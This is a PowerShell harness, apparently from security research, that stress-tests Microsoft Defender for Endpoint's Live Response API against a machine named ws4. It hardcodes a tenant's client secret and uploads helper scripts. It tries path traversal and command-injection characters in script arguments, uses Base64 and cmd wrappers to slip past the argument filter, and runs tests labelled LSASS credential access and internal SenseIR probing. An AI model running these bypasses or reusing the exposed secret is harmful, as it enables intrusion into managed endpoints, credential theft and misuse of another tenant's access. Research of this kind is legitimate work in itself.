# ============================================================================
#   STRESS TEST ROUND 3 - Comprehensive 6-Category, 25+ Test Suite
#   Building on all previous findings from rounds 1 & 2
#
#   Categories:
#     A. Scriptless Execution (no upload needed)
#     B. Forbidden Character Deep Dive (hex dump proof)
#     C. Wrapper-Based Execution (B64 + cmd wrappers)
#     D. Deep LSASS & Credential Access
#     E. Internal SenseIR/MDE API Probing
#     F. Transcript Side Channel (expanded)
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"  # ws4
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"

$scriptDir = Join-Path $PSScriptRoot "scripts"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  STRESS TEST ROUND 3 - Full Retest From Scratch" -ForegroundColor Cyan
Write-Host "  Target: ws4 ($MachineId)" -ForegroundColor Cyan
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = 'grant_type=client_credentials' + '&client_id=' + $AppId + '&client_secret=' + $escapedSecret + '&resource=https://api.securitycenter.microsoft.com'
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPER FUNCTIONS
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token)
    $curlArgs = @(
        '-sS', '-w', '%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', 'HasParameters=true',
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $curlStr = $curlOut -join "`n"
    $httpCode = ""
    if ($curlStr -match '(\d{3})$') { $httpCode = $Matches[1] }
    if ($curlStr -match '"sha256"') { return @{ OK = $true; Code = $httpCode } }
    return @{ OK = $false; Code = $httpCode; Error = $curlStr }
}

function Execute-AndWait {
    param([string]$MachineId, [hashtable]$CommandObj, [string]$Token, [int]$MaxWaitSec = 240)
    $authH = @{ "Authorization" = "Bearer $Token" }
    $jsonH = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $execBody = $CommandObj | ConvertTo-Json -Depth 5

    $actionId = $null
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH -Method POST -Body $execBody
        $actionId = $resp.id
    } catch {
        $errMsg = "$_"
        if ($errMsg -match "ActiveRequestAlreadyExists") {
            $rxPat = '"id"\s*:\s*"(\w+-\w+-\w+-\w+-\w+)"'
            $idPat = [regex]::Match($errMsg, $rxPat)
            if ($idPat.Success) {
                try {
                    Write-Host "    Cancelling active request..." -ForegroundColor Gray
                    $cancelJson = @{ Comment = "clear" } | ConvertTo-Json -Compress
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($idPat.Groups[1].Value)/cancel" -Headers $jsonH -Method POST -Body $cancelJson | Out-Null
                    Start-Sleep -Seconds 20
                    $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH -Method POST -Body $execBody
                    $actionId = $resp.id
                } catch { return @{ Status = "BLOCKED"; Output = "$_" } }
            }
        } else { return @{ Status = "EXEC_FAILED"; Output = $errMsg } }
    }
    if (-not $actionId) { return @{ Status = "NO_ID"; Output = "No action ID returned" } }

    $iterations = [math]::Ceiling($MaxWaitSec / 3)
    for ($i = 1; $i -le $iterations; $i++) {
        Start-Sleep -Seconds 3
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $authH
            if ($status.status -eq "Succeeded") {
                $output = ""
                for ($idx = 0; $idx -lt $CommandObj.Commands.Count; $idx++) {
                    try {
                        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=$idx)" -Headers $authH
                        if ($dlResp.value) {
                            $content = Invoke-WebRequest -Uri $dlResp.value -UseBasicParsing
                            $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                            try {
                                $json = $text | ConvertFrom-Json
                                if ($json.script_output) { $output += $json.script_output }
                                elseif ($json.script_errors) { $output += "ERRORS: $($json.script_errors)" }
                            } catch { $output += $text }
                        }
                    } catch {}
                }
                return @{ Status = "SUCCESS"; Output = $output }
            }
            elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                return @{ Status = $status.status; Output = "Action $($status.status)" }
            }
        } catch {}
        if (($i % 10) -eq 0) { $e = $i*3; Write-Host "    Polling... ${e}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "" }
}

# Simple API test (no execution, just HTTP call)
function Test-APICall {
    param([hashtable]$CommandObj, [string]$Label)
    $execBody = $CommandObj | ConvertTo-Json -Depth 5
    $result = @{}
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH -Method POST -Body $execBody
        if ($resp.id) {
            $cancelUrl = "https://api.securitycenter.microsoft.com/api/machineactions/$($resp.id)/cancel"
            $cBody = @{ Comment = "test" } | ConvertTo-Json -Compress
            try { Invoke-RestMethod -Uri $cancelUrl -Headers $jsonH -Method POST -Body $cBody | Out-Null } catch {}
        }
        $result.Status = "ACCEPTED"
        $result.Output = "API accepted request (id=$($resp.id))"
    } catch {
        $errMsg = "$_"
        $httpCode = "?"
        if ($errMsg -match "(\d{3})") { $httpCode = $Matches[1] }
        if ($errMsg -match "ActiveRequestAlreadyExists") {
            $result.Status = "ACTIVE_EXISTS"
            $result.Output = "Another request active"
        } else {
            $maxLen = [Math]::Min(300, $errMsg.Length)
            $result.Status = "REJECTED_$httpCode"
            $result.Output = $errMsg.Substring(0, $maxLen)
        }
    }
    return $result
}

function Show-R {
    param($s)
    if ($s -eq "SUCCESS" -or $s -eq "ACCEPTED") {
        Write-Host "  $s" -ForegroundColor Green
    } else {
        Write-Host "  $s" -ForegroundColor Red
    }
}

function Show-Summary {
    param($Label, $Cat, $PassVal)
    Write-Host "`n[$Label]" -ForegroundColor Yellow
    foreach ($kv in ($Cat.GetEnumerator() | Sort-Object Name)) {
        $pass = $kv.Value.Status -eq $PassVal
        $icon = if ($pass) { "PASS" } else { "FAIL" }
        $detail = ""
        if ($kv.Value.Output -match "RAW_LENGTH:\s+(\d+)") { $detail += " len=$($Matches[1])" }
        if ($kv.Value.Output -match "EXEC_STATUS:\s+(\S+)") { $detail += " exec=$($Matches[1])" }
        $c = if ($pass) { "Green" } else { "Red" }
        Write-Host "  $($kv.Key): $icon ($($kv.Value.Status))$detail" -ForegroundColor $c
    }
}

# ========================================================================
#  LOAD SCRIPT CONTENTS FROM FILES
# ========================================================================

$bareContent = Get-Content (Join-Path $scriptDir "st3_bare.ps1") -Raw
$b64ExecContent = Get-Content (Join-Path $scriptDir "st3_b64exec.ps1") -Raw
$argsForbiddenContent = Get-Content (Join-Path $scriptDir "st3_argsforbidden.ps1") -Raw
$cmdWrapContent = Get-Content (Join-Path $scriptDir "st3_cmdwrap.ps1") -Raw
$deepContent = Get-Content (Join-Path $scriptDir "st3_deep.ps1") -Raw
$internalContent = Get-Content (Join-Path $scriptDir "st3_internal.ps1") -Raw
$transcriptContent = Get-Content (Join-Path $scriptDir "st3_transcript.ps1") -Raw

Write-Host "[LOAD] All 7 script contents loaded from $scriptDir" -ForegroundColor Green

# ========================================================================
#  UPLOAD ALL SCRIPTS (with rate limit delays)
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Yellow
Write-Host "  PHASE 1: UPLOADING SCRIPTS" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow

$allScripts = [ordered]@{
    "st3_bare.ps1"          = $bareContent
    "st3_b64exec.ps1"       = $b64ExecContent
    "st3_argsforbidden.ps1" = $argsForbiddenContent
    "st3_cmdwrap.ps1"       = $cmdWrapContent
    "st3_deep.ps1"          = $deepContent
    "st3_internal.ps1"      = $internalContent
    "st3_transcript.ps1"    = $transcriptContent
}

$uploaded = @()
$uploadCount = 0
foreach ($kv in $allScripts.GetEnumerator()) {
    $uploadCount++
    $tmpFile = Join-Path $env:TEMP $kv.Key
    [System.IO.File]::WriteAllText($tmpFile, $kv.Value, [System.Text.Encoding]::UTF8)
    $result = Upload-ScriptCurl -FileName $kv.Key -FilePath $tmpFile -Token $token
    if ($result.OK) {
        Write-Host "  [$uploadCount/7] OK: $($kv.Key)" -ForegroundColor Green
        $uploaded += $kv.Key
    } else {
        Write-Host "  [$uploadCount/7] FAIL: $($kv.Key) (HTTP $($result.Code))" -ForegroundColor Red
        if ($result.Error) { Write-Host "    $($result.Error | Select-Object -Last 1)" -ForegroundColor Gray }
    }
    Remove-Item $tmpFile -Force -ErrorAction SilentlyContinue
    if ($uploadCount -lt $allScripts.Count) {
        Write-Host "    (waiting 15s for rate limit...)" -ForegroundColor Gray
        Start-Sleep -Seconds 15
    }
}
Write-Host "  Uploaded: $($uploaded.Count)/$($allScripts.Count)" -ForegroundColor Cyan

# ========================================================================
#  CATEGORY A: SCRIPTLESS EXECUTION TESTS
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  CATEGORY A: SCRIPTLESS EXECUTION (no upload)" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$catA = @{}

# A1: Empty ScriptName
Write-Host "[A1] Empty ScriptName" -ForegroundColor Yellow
$catA["A1_EMPTY"] = Test-APICall -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "" }) }); Comment = "A1" } -Label "Empty"
Show-R $catA["A1_EMPTY"].Status
Start-Sleep -Seconds 3

# A2: Inline PS code as ScriptName
Write-Host "[A2] Inline code as ScriptName" -ForegroundColor Yellow
$catA["A2_INLINE"] = Test-APICall -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "Write-Output hello" }) }); Comment = "A2" } -Label "Inline"
Show-R $catA["A2_INLINE"].Status
Start-Sleep -Seconds 3

# A3: Path traversal variations
Write-Host "[A3] Path traversal in ScriptName" -ForegroundColor Yellow
$catA["A3_PATHTRAVERSAL"] = Test-APICall -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "..\..\Windows\System32\calc.exe" }) }); Comment = "A3" } -Label "PathTraversal"
Show-R $catA["A3_PATHTRAVERSAL"].Status
Start-Sleep -Seconds 3

# A4: System script name
Write-Host "[A4] System script name" -ForegroundColor Yellow
$catA["A4_SYSSCRIPT"] = Test-APICall -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "winrm.cmd" }) }); Comment = "A4" } -Label "SysScript"
Show-R $catA["A4_SYSSCRIPT"].Status
Start-Sleep -Seconds 3

# A5: ScriptName with .ps1 extension but nonexistent
Write-Host "[A5] Nonexistent script name" -ForegroundColor Yellow
$rndName = "definitely_not_exists_$(Get-Random).ps1"
$catA["A5_NONEXIST"] = Test-APICall -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = $rndName }) }); Comment = "A5" } -Label "Nonexist"
Show-R $catA["A5_NONEXIST"].Status
Start-Sleep -Seconds 3

# A6: PutFile + RunScript chain (PutFile script to disk, then run by same name)
Write-Host "[A6] PutFile + RunScript chain" -ForegroundColor Yellow
$catA["A6_PUTFILE_CHAIN"] = Test-APICall -CommandObj @{
    Commands = @(
        @{ type = "PutFile"; params = @(@{ key = "FileName"; value = "st3_putfile_test.ps1" }) },
        @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_putfile_test.ps1" }) }
    )
    Comment = "A6"
} -Label "PutFileChain"
Show-R $catA["A6_PUTFILE_CHAIN"].Status
Start-Sleep -Seconds 5

# ========================================================================
#  CATEGORY B: FORBIDDEN CHARACTER DEEP DIVE
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  CATEGORY B: FORBIDDEN CHAR TESTING (hex dump)" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$catB = @{}

$forbiddenTests = [ordered]@{
    "B1_SEMICOLON"    = "echo BEFORE_SEMI ; echo AFTER_SEMI"
    "B2_PIPE"         = "Get-Process | Select-Object -First 1 -ExpandProperty Name"
    "B3_AMPERSAND"    = "echo BEFORE_AMP & echo AFTER_AMP"
    "B4_DOLLAR"       = "Write-Output $env:COMPUTERNAME"
    "B5_EXCLAIM"      = "Write-Output 'hello!world'"
    "B6_COMBINED"     = "echo A; echo B | Out-String"
    "B7_BACKTICK"     = "echo tick``semi; after"
    "B8_PARENS"       = "echo (Get-Date)"
    "B9_BRACES"       = "echo @{a=1}"
    "B10_REDIRECT"    = "echo test > NUL"
}

foreach ($kv in $forbiddenTests.GetEnumerator()) {
    $testName = $kv.Key
    $testValue = $kv.Value
    Write-Host "[$testName] Testing: $testValue" -ForegroundColor Yellow
    $catB[$testName] = Execute-AndWait -MachineId $MachineId -CommandObj @{
        Commands = @(@{
            type = "RunScript"
            params = @(
                @{ key = "ScriptName"; value = "st3_argsforbidden.ps1" },
                @{ key = "Args"; value = $testValue }
            )
        })
        Comment = $testName
    } -Token $token
    Show-R $catB[$testName].Status
    Start-Sleep -Seconds 8
}

# ========================================================================
#  CATEGORY C: BARE + WRAPPER EXECUTION
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  CATEGORY C: BARE + WRAPPER EXECUTION" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$catC = @{}

# C1: BARE execution (re-run)
Write-Host "[C1] BARE execution" -ForegroundColor Yellow
$catC["C1_BARE"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_bare.ps1" }) }); Comment = "C1_BARE" } -Token $token
Show-R $catC["C1_BARE"].Status
Start-Sleep -Seconds 8

# C2: B64 executor with whoami /priv
Write-Host "[C2] B64 executor - whoami /priv" -ForegroundColor Yellow
$b64cmd = 'Write-Output "=== B64 TEST ==="; whoami /priv; Write-Output "=== DONE ==="'
$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64cmd))
$catC["C2_B64_WHOAMI"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64Payload }) }); Comment = "C2_B64" } -Token $token
Show-R $catC["C2_B64_WHOAMI"].Status
Start-Sleep -Seconds 8

# C3: CMD wrapper - system info
Write-Host "[C3] CMD wrapper - system info" -ForegroundColor Yellow
$catC["C3_CMD_SYSINFO"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_cmdwrap.ps1" }, @{ key = "Args"; value = "whoami /priv" }) }); Comment = "C3_CMD" } -Token $token
Show-R $catC["C3_CMD_SYSINFO"].Status
Start-Sleep -Seconds 8

# C4: B64 executor with full bare test payload
Write-Host "[C4] B64 executor - full bare payload" -ForegroundColor Yellow
$b64Full = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($bareContent))
$catC["C4_B64_FULL"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_b64exec.ps1" }, @{ key = "Args"; value = $b64Full }) }); Comment = "C4_B64FULL" } -Token $token
Show-R $catC["C4_B64_FULL"].Status
Start-Sleep -Seconds 8

# ========================================================================
#  CATEGORY D: DEEP LSASS & CREDENTIAL ACCESS
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  CATEGORY D: DEEP LSASS & CREDENTIALS" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$catD = @{}

Write-Host "[D1] Deep credential access test" -ForegroundColor Yellow
$catD["D1_DEEP"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_deep.ps1" }) }); Comment = "D1_DEEP" } -Token $token -MaxWaitSec 300
Show-R $catD["D1_DEEP"].Status
Start-Sleep -Seconds 8

# ========================================================================
#  CATEGORY E: INTERNAL SENSEIR / MDE PROBING
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  CATEGORY E: INTERNAL SENSEIR PROBING" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$catE = @{}

Write-Host "[E1] Internal API / SenseIR probe" -ForegroundColor Yellow
$catE["E1_INTERNAL"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_internal.ps1" }) }); Comment = "E1_INTERNAL" } -Token $token -MaxWaitSec 300
Show-R $catE["E1_INTERNAL"].Status
Start-Sleep -Seconds 8

# ========================================================================
#  CATEGORY F: TRANSCRIPT SIDE CHANNEL
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  CATEGORY F: TRANSCRIPT SIDE CHANNEL" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$catF = @{}

Write-Host "[F1] Expanded transcript side channel" -ForegroundColor Yellow
$catF["F1_TRANSCRIPT"] = Execute-AndWait -MachineId $MachineId -CommandObj @{ Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_transcript.ps1" }) }); Comment = "F1_TRANSCRIPT" } -Token $token -MaxWaitSec 300
Show-R $catF["F1_TRANSCRIPT"].Status

# ========================================================================
#  RESULTS
# ========================================================================

Write-Host ""
Write-Host "================================================================" -ForegroundColor Green
Write-Host "  ALL RESULTS" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green

$allResults = @{}
foreach ($cat in @($catA, $catB, $catC, $catD, $catE, $catF)) {
    foreach ($kv in $cat.GetEnumerator()) { $allResults[$kv.Key] = $kv.Value }
}

foreach ($kv in ($allResults.GetEnumerator() | Sort-Object Name)) {
    Write-Host ""
    Write-Host "--- $($kv.Key) ---" -ForegroundColor Cyan
    $color = switch ($kv.Value.Status) { "SUCCESS" { "Green" } "ACCEPTED" { "Green" } default { "Red" } }
    Write-Host "  Status: $($kv.Value.Status)" -ForegroundColor $color

    if ($kv.Value.Output -and $kv.Value.Output.Length -gt 0) {
        $lines = $kv.Value.Output -split "`n" | Select-Object -First 60
        foreach ($line in $lines) {
            $lt = $line.TrimEnd()
            if ($lt) { Write-Host "  $lt" -ForegroundColor White }
        }
    }
}

# Summary tables
Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  SUMMARY BY CATEGORY" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

Show-Summary "CAT A - SCRIPTLESS" $catA "ACCEPTED"
Show-Summary "CAT B - FORBIDDEN CHARS" $catB "SUCCESS"
Show-Summary "CAT C - WRAPPERS" $catC "SUCCESS"
Show-Summary "CAT D - LSASS/CREDS" $catD "SUCCESS"
Show-Summary "CAT E - INTERNAL API" $catE "SUCCESS"
Show-Summary "CAT F - TRANSCRIPT" $catF "SUCCESS"

# ========================================================================
#  CLEANUP
# ========================================================================

Write-Host "`n[CLEANUP] Deleting uploaded scripts..." -ForegroundColor Yellow
foreach ($name in $uploaded) {
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$name" -Headers $authH -Method DELETE | Out-Null
        Write-Host "  Deleted: $name" -ForegroundColor Gray
    } catch { Write-Host "  Failed to delete: $name" -ForegroundColor Gray }
}

Write-Host "`n================================================================" -ForegroundColor Green
$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
Write-Host "  ROUND 3 COMPLETE - $endTs" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green
